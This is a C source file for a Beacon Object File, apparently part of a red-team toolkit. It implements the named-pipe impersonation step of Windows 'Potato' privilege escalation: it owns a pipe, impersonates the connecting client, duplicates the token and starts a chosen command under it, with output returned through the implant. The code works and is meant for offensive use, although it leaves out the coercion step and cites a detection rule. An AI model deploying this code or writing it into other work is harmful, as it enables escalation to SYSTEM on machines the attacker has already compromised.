/* potato.c — Windows "Potato"-family NAMED-PIPE IMPERSONATION primitive.
 *
 * Every modern Potato (PrintSpoofer, SweetPotato, GodPotato, RoguePotato,
 * JuicyPotato, …) is built from TWO halves:
 *
 *   (1) COERCION  — make a SYSTEM service authenticate to a named pipe WE own
 *                   (spoolss RPC, EFSRPC/PetitPotam, DCOM, …).
 *   (2) IMPERSONATION — accept that connection, ImpersonateNamedPipeClient(),
 *                   duplicate the resulting token to a primary token, and
 *                   start a process with it (=> SYSTEM).
 *
 * THIS BOF IMPLEMENTS HALF (2) ONLY. It contains NO coercer: there is no spoolss
 * RPC call, no DCOM, no EFSRPC here. That is a DELIBERATE, DOCUMENTED SCOPE
 * DECISION, not an oversight:
 *
 *   The coercion arguments (pipe path vs. pszLocalMachine vs. pszPackageName,
 *   the exact MS-RPRN/DCOM struct layout, the target service) are the part that
 *   cannot be validated off Windows. Shipping a coercer that "looks right" and
 *   silently does nothing is precisely the failure mode this repository treats
 *   as a bug (pitfall 15: 60/64 BusyBOF tools printed success and did nothing).
 *   The impersonation half, by contrast, is deterministic Win32 API plumbing,
 *   and this BOF's `selftest` mode EXERCISES it end-to-end on a real Windows
 *   host without needing SYSTEM — proving the mechanism before you rely on it.
 *
 *   Coercion for the real escalation comes from an operator-supplied, separately
 *   validated primitive (an upstream PrintSpoofer/GodPotato/… binary or BOF),
 *   listed in the armory reference catalog. Point it at the pipe this BOF owns.
 *
 * Modes (arg order matches pkg/bof/potatobof.BuildPayload):
 *   mode   (string) "selftest" | "impersonate"
 *   pipe   (string) pipe name for "impersonate" (bare, or with the
 *                   \\.\pipe\ prefix); ignored for "selftest" (a random name is
 *                   generated so two runs never collide).
 *   cmd    (string) command line to run UNDER the impersonated token. Empty =>
 *                   report the token identity only (no process is started).
 *   timeout(int32)  seconds to wait for a client to connect. 0 => 30; clamped
 *                   to [5, 300] so a BOF can never hold the loader's single
 *                   execution slot forever (pitfall 14).
 *
 * SELFTEST: the BOF creates a pipe, spawns a client in its own process, connects,
 * impersonates that client, duplicates the token and reports the identity — and,
 * if SeImpersonatePrivilege is held, starts `cmd /c whoami` under it. This proves
 * ConnectNamedPipe -> ImpersonateNamedPipeClient -> DuplicateTokenEx ->
 * CreateProcessWithTokenW on the actual host, with no exploit and no privilege
 * change (the client is the same user). If step (2) ever regresses, `selftest`
 * says so instead of the operator finding out mid-engagement.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY.
 * Detection: detection/sigma/windows_potato_impersonation.yml
 */
#include <windows.h>

/* ---- Beacon API (subset) ------------------------------------------------- */
typedef struct {
    char *original;
    char *buffer;
    int   length;
    int   size;
} datap;

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

__declspec(dllimport) void  BeaconDataParse(datap *parser, char *buffer, int size);
__declspec(dllimport) char *BeaconDataExtract(datap *parser, int *size);
__declspec(dllimport) int   BeaconDataInt(datap *parser);
__declspec(dllimport) void  BeaconPrintf(int type, const char *fmt, ...);
__declspec(dllimport) void  BeaconOutput(int type, const char *data, int len);

/* ---- Win32 imports (LIB$Func => __imp_LIB$Func via the COFF loader) ------- */
#define WINBOF_IMPORT __declspec(dllimport)
#define WINBOF_STDCALL __stdcall

/* KERNEL32 */
WINBOF_IMPORT HANDLE WINBOF_STDCALL KERNEL32$CreateNamedPipeW(LPCWSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$ConnectNamedPipe(HANDLE, LPOVERLAPPED);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$DisconnectNamedPipe(HANDLE);
WINBOF_IMPORT HANDLE WINBOF_STDCALL KERNEL32$CreateFileW(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$PeekNamedPipe(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
WINBOF_IMPORT HANDLE WINBOF_STDCALL KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
WINBOF_IMPORT DWORD  WINBOF_STDCALL KERNEL32$WaitForSingleObject(HANDLE, DWORD);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$CloseHandle(HANDLE);
WINBOF_IMPORT HANDLE WINBOF_STDCALL KERNEL32$CreateEventW(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCWSTR);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$CancelIo(HANDLE);
WINBOF_IMPORT DWORD  WINBOF_STDCALL KERNEL32$GetLastError(void);
WINBOF_IMPORT HANDLE WINBOF_STDCALL KERNEL32$GetCurrentThread(void);
WINBOF_IMPORT DWORD  WINBOF_STDCALL KERNEL32$GetCurrentThreadId(void);
WINBOF_IMPORT DWORD  WINBOF_STDCALL KERNEL32$GetTickCount(void);
WINBOF_IMPORT void   WINBOF_STDCALL KERNEL32$Sleep(DWORD);
WINBOF_IMPORT int    WINBOF_STDCALL KERNEL32$MultiByteToWideChar(UINT, DWORD, LPCCH, int, LPWSTR, int);
WINBOF_IMPORT int    WINBOF_STDCALL KERNEL32$WideCharToMultiByte(UINT, DWORD, LPCWCH, int, LPSTR, int, LPCCH, LPBOOL);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$CreatePipe(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$SetHandleInformation(HANDLE, DWORD, DWORD);
WINBOF_IMPORT BOOL   WINBOF_STDCALL KERNEL32$GetExitCodeProcess(HANDLE, LPDWORD);
WINBOF_IMPORT HLOCAL WINBOF_STDCALL KERNEL32$LocalFree(HLOCAL);

/* ADVAPI32 */
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$ImpersonateNamedPipeClient(HANDLE);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$OpenThreadToken(HANDLE, DWORD, BOOL, PHANDLE);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$DuplicateTokenEx(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$CreateProcessWithTokenW(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$RevertToSelf(void);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$GetTokenInformation(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, LPDWORD);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$LookupAccountSidW(LPCWSTR, PSID, LPWSTR, LPDWORD, LPWSTR, LPDWORD, PSID_NAME_USE);
WINBOF_IMPORT BOOL WINBOF_STDCALL ADVAPI32$ConvertSidToStringSidW(PSID, LPWSTR*);

/* ---- freestanding helpers (no CRT) --------------------------------------- */
static void b_zero(void *dst, unsigned long n) {
    unsigned char *d = (unsigned char *)dst;
    while (n--) *d++ = 0;
}
static int b_len(const wchar_t *s) { int n = 0; while (s[n]) n++; return n; }
static void w_cpy(wchar_t *dst, const wchar_t *src, int cap) {
    int i = 0;
    while (src[i] && i < cap - 1) { dst[i] = src[i]; i++; }
    dst[i] = 0;
}
/* Convert a wide string to UTF-8 for BeaconPrintf, which carries %s (char*). */
static void w_to_a(const wchar_t *w, char *out, int cap) {
    if (cap <= 0) return;
    out[0] = 0;
    if (!w || !w[0]) return;
    int n = KERNEL32$WideCharToMultiByte(CP_UTF8, 0, w, -1, out, cap, 0, 0);
    if (n <= 0) n = KERNEL32$WideCharToMultiByte(CP_ACP, 0, w, -1, out, cap, 0, 0);
    if (n <= 0) out[0] = 0;
    out[cap - 1] = 0;
}
static int a_to_w(const char *a, wchar_t *out, int cap) {
    if (cap <= 0) return 0;
    out[0] = 0;
    if (!a || !a[0]) return 0;
    int n = KERNEL32$MultiByteToWideChar(CP_UTF8, 0, a, -1, out, cap);
    if (n <= 0) n = KERNEL32$MultiByteToWideChar(CP_ACP, 0, a, -1, out, cap);
    if (n <= 0) { out[0] = 0; return 0; }
    out[cap - 1] = 0;
    return n - 1;
}

#define MAX_PIPE 256 /* wide chars; \\.\pipe\ + a name */

static HANDLE g_pipe = INVALID_HANDLE_VALUE;
static wchar_t g_pipeName[MAX_PIPE];
static volatile DWORD g_clientErr = 0;

/* selftest client: connect to our own pipe from a second thread and hold the
 * connection open long enough for the server to impersonate it. */
static DWORD WINBOF_STDCALL selftest_client(LPVOID unused) {
    (void)unused;
    HANDLE h = KERNEL32$CreateFileW(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, 0,
                                    OPEN_EXISTING, 0, 0);
    if (h == INVALID_HANDLE_VALUE) {
        g_clientErr = KERNEL32$GetLastError();
        return 1;
    }
    DWORD wrote = 0;
    const char *msg = "selftest";
    KERNEL32$WriteFile(h, msg, 8, &wrote, 0);
    KERNEL32$Sleep(2000); /* stay connected while the server impersonates */
    KERNEL32$CloseHandle(h);
    return 0;
}

/* Render the identity a token represents (domain\name + SID string). */
static void report_token_identity(HANDLE tok) {
    unsigned char buf[1024];
    DWORD need = 0;
    if (!ADVAPI32$GetTokenInformation(tok, TokenUser, buf, sizeof(buf), &need)) {
        BeaconPrintf(CALLBACK_ERROR, "  GetTokenInformation(TokenUser) failed: %lu",
                     KERNEL32$GetLastError());
        return;
    }
    TOKEN_USER *tu = (TOKEN_USER *)buf;

    wchar_t name[256], dom[256];
    DWORD nlen = 256, dlen = 256;
    SID_NAME_USE use;
    name[0] = 0; dom[0] = 0;
    char aname[300], adom[300], line[700];
    if (ADVAPI32$LookupAccountSidW(0, tu->User.Sid, name, &nlen, dom, &dlen, &use)) {
        w_to_a(name, aname, sizeof(aname));
        w_to_a(dom, adom, sizeof(adom));
        BeaconPrintf(CALLBACK_OUTPUT, "  impersonated identity: %s\\%s", adom, aname);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "  impersonated identity: <LookupAccountSid failed: %lu>",
                     KERNEL32$GetLastError());
    }

    wchar_t *sidStr = 0;
    if (ADVAPI32$ConvertSidToStringSidW(tu->User.Sid, &sidStr)) {
        w_to_a(sidStr, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "  impersonated SID: %s", line);
        KERNEL32$LocalFree(sidStr);
    }
}

/* Start `cmdline` under the given (primary) token and stream its stdout/stderr
 * back through normal Beacon output. Bounded so it can never wedge the slot. */
static void run_as_token(HANDLE token, const wchar_t *cmdline) {
    HANDLE rd = 0, wr = 0;
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = 0;
    sa.bInheritHandle = TRUE;
    if (!KERNEL32$CreatePipe(&rd, &wr, &sa, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "  CreatePipe failed: %lu", KERNEL32$GetLastError());
        return;
    }
    KERNEL32$SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si;
    b_zero(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = wr;
    si.hStdError = wr;
    si.hStdInput = 0;

    PROCESS_INFORMATION pi;
    b_zero(&pi, sizeof(pi));

    /* CreateProcessWithTokenW needs a MUTABLE command line buffer. */
    wchar_t buf[2048];
    w_cpy(buf, cmdline, 2048);

    if (!ADVAPI32$CreateProcessWithTokenW(token, LOGON_WITH_PROFILE, 0, buf, 0, 0, 0, &si, &pi)) {
        DWORD e = KERNEL32$GetLastError();
        BeaconPrintf(CALLBACK_ERROR,
                     "  CreateProcessWithTokenW failed: %lu (needs SeImpersonatePrivilege on the caller)",
                     e);
        KERNEL32$CloseHandle(wr);
        KERNEL32$CloseHandle(rd);
        return;
    }
    KERNEL32$CloseHandle(wr);

    unsigned char out[1024];
    unsigned long total = 0;
    int guard = 0, done = 0;
    while (!done && guard++ < 4096) {
        DWORD avail = 0;
        if (KERNEL32$PeekNamedPipe(rd, 0, 0, 0, &avail, 0) && avail > 0) {
            DWORD got = 0;
            if (KERNEL32$ReadFile(rd, out, sizeof(out), &got, 0) && got > 0) {
                BeaconOutput(CALLBACK_OUTPUT, (const char *)out, (int)got);
                total += got;
                if (total > (1u << 20)) break; /* 1 MiB cap */
                continue;
            }
            break; /* read failed: pipe closed */
        }
        DWORD st = KERNEL32$WaitForSingleObject(pi.hProcess, 50);
        if (st == WAIT_OBJECT_0) {
            DWORD a2 = 0;
            if (KERNEL32$PeekNamedPipe(rd, 0, 0, 0, &a2, 0) && a2 > 0) continue; /* final drain */
            done = 1;
        }
    }
    DWORD code = 0;
    KERNEL32$GetExitCodeProcess(pi.hProcess, &code);
    BeaconPrintf(CALLBACK_OUTPUT, "  [child exited, code=%lu, %lu bytes captured]",
                 code, total);
    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
    KERNEL32$CloseHandle(rd);
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    char *mode = BeaconDataExtract(&parser, 0);
    char *pipeArg = BeaconDataExtract(&parser, 0);
    char *cmd = BeaconDataExtract(&parser, 0);
    int timeout = BeaconDataInt(&parser);

    int selftest = (mode && (mode[0] == 's' || mode[0] == 'S'));
    if (timeout <= 0) timeout = 30;
    if (timeout < 5) timeout = 5;
    if (timeout > 300) timeout = 300;

    BeaconPrintf(CALLBACK_OUTPUT, "[potato] mode=%s (named-pipe impersonation half; NO coercer built in)",
                 selftest ? "selftest" : "impersonate");

    /* ---- build the pipe name ------------------------------------------- */
    b_zero(g_pipeName, sizeof(g_pipeName));
    if (!selftest && pipeArg && pipeArg[0]) {
        wchar_t wtmp[MAX_PIPE];
        a_to_w(pipeArg, wtmp, MAX_PIPE);
        /* Accept either a bare name or a fully-qualified \\.\pipe\ path. */
        if (wtmp[0] == '\\') {
            w_cpy(g_pipeName, wtmp, MAX_PIPE);
        } else {
            wchar_t prefix[] = L"\\\\.\\pipe\\";
            w_cpy(g_pipeName, prefix, MAX_PIPE);
            int base = b_len(prefix), i = 0;
            while (wtmp[i] && base + i < MAX_PIPE - 1) { g_pipeName[base + i] = wtmp[i]; i++; }
            g_pipeName[base + i] = 0;
        }
        if (!g_pipeName[0]) {
            BeaconPrintf(CALLBACK_ERROR, "[!] empty pipe name after parsing %s", pipeArg);
            return;
        }
    } else {
        wchar_t prefix[] = L"\\\\.\\pipe\\rd_potato_";
        w_cpy(g_pipeName, prefix, MAX_PIPE);
        int base = b_len(prefix);
        unsigned long r = (unsigned long)(KERNEL32$GetTickCount() ^ (KERNEL32$GetCurrentThreadId() * 2654435761u));
        /* 6-char zero-padded decimal; no CRT printf. */
        for (int k = 5; k >= 0; k--) { g_pipeName[base + k] = (wchar_t)('0' + (r % 10)); r /= 10; }
        g_pipeName[base + 6] = 0;
    }
    {
        char aname[MAX_PIPE];
        w_to_a(g_pipeName, aname, sizeof(aname));
        BeaconPrintf(CALLBACK_OUTPUT, "[*] owning pipe: %s", aname);
    }

    /* ---- create the pipe ------------------------------------------------ */
    g_pipe = KERNEL32$CreateNamedPipeW(
        g_pipeName,
        PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
        PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT,
        1, 4096, 4096, 0, 0);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[!] CreateNamedPipeW failed: %lu", KERNEL32$GetLastError());
        return;
    }

    /* ---- selftest: connect a client from our own process --------------- */
    g_clientErr = 0;
    if (selftest) {
        HANDLE ct = KERNEL32$CreateThread(0, 0, selftest_client, 0, 0, 0);
        if (ct) KERNEL32$CloseHandle(ct);
    }

    /* ---- wait for a client (bounded; overlapped connect) ---------------- */
    OVERLAPPED ovl;
    b_zero(&ovl, sizeof(ovl));
    ovl.hEvent = KERNEL32$CreateEventW(0, TRUE, FALSE, 0);
    BOOL ok = KERNEL32$ConnectNamedPipe(g_pipe, &ovl);
    DWORD err = KERNEL32$GetLastError();
    if (!ok && err == ERROR_IO_PENDING) {
        DWORD w = KERNEL32$WaitForSingleObject(ovl.hEvent, (DWORD)timeout * 1000);
        if (w != WAIT_OBJECT_0) {
            BeaconPrintf(CALLBACK_ERROR,
                         "[!] no client connected within %d s — coercion did not fire "
                         "(this BOF owns the pipe; the coercer is external)", timeout);
            KERNEL32$CancelIo(g_pipe);
            if (ovl.hEvent) KERNEL32$CloseHandle(ovl.hEvent);
            KERNEL32$CloseHandle(g_pipe);
            return;
        }
    } else if (!ok && err != ERROR_PIPE_CONNECTED) {
        BeaconPrintf(CALLBACK_ERROR, "[!] ConnectNamedPipe failed: %lu", err);
        if (ovl.hEvent) KERNEL32$CloseHandle(ovl.hEvent);
        KERNEL32$CloseHandle(g_pipe);
        return;
    }
    if (ovl.hEvent) KERNEL32$CloseHandle(ovl.hEvent);
    if (selftest && g_clientErr) {
        BeaconPrintf(CALLBACK_ERROR, "[!] selftest client could not open the pipe: %lu", g_clientErr);
    }

    /* ---- impersonate the connected client ------------------------------ */
    BeaconPrintf(CALLBACK_OUTPUT, "[*] client connected — impersonating");
    if (!ADVAPI32$ImpersonateNamedPipeClient(g_pipe)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] ImpersonateNamedPipeClient failed: %lu", KERNEL32$GetLastError());
        KERNEL32$DisconnectNamedPipe(g_pipe);
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    HANDLE hThreadTok = 0, hPrimary = 0;
    if (!ADVAPI32$OpenThreadToken(KERNEL32$GetCurrentThread(), TOKEN_ALL_ACCESS, TRUE, &hThreadTok)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] OpenThreadToken failed: %lu", KERNEL32$GetLastError());
    } else if (!ADVAPI32$DuplicateTokenEx(hThreadTok, MAXIMUM_ALLOWED, 0, SecurityImpersonation,
                                           TokenPrimary, &hPrimary)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] DuplicateTokenEx failed: %lu", KERNEL32$GetLastError());
    } else {
        report_token_identity(hPrimary);
        if (cmd && cmd[0]) {
            wchar_t wcmd[2048];
            a_to_w(cmd, wcmd, 2048);
            BeaconPrintf(CALLBACK_OUTPUT, "[*] starting process under the impersonated token");
            run_as_token(hPrimary, wcmd);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[i] no command given — token identity reported only. "
                         "Pass --cmd '<command>' to start a process under it.");
        }
    }

    if (hPrimary) KERNEL32$CloseHandle(hPrimary);
    if (hThreadTok) KERNEL32$CloseHandle(hThreadTok);
    ADVAPI32$RevertToSelf();
    KERNEL32$DisconnectNamedPipe(g_pipe);
    KERNEL32$CloseHandle(g_pipe);
    BeaconPrintf(CALLBACK_OUTPUT, "[potato] done");
}
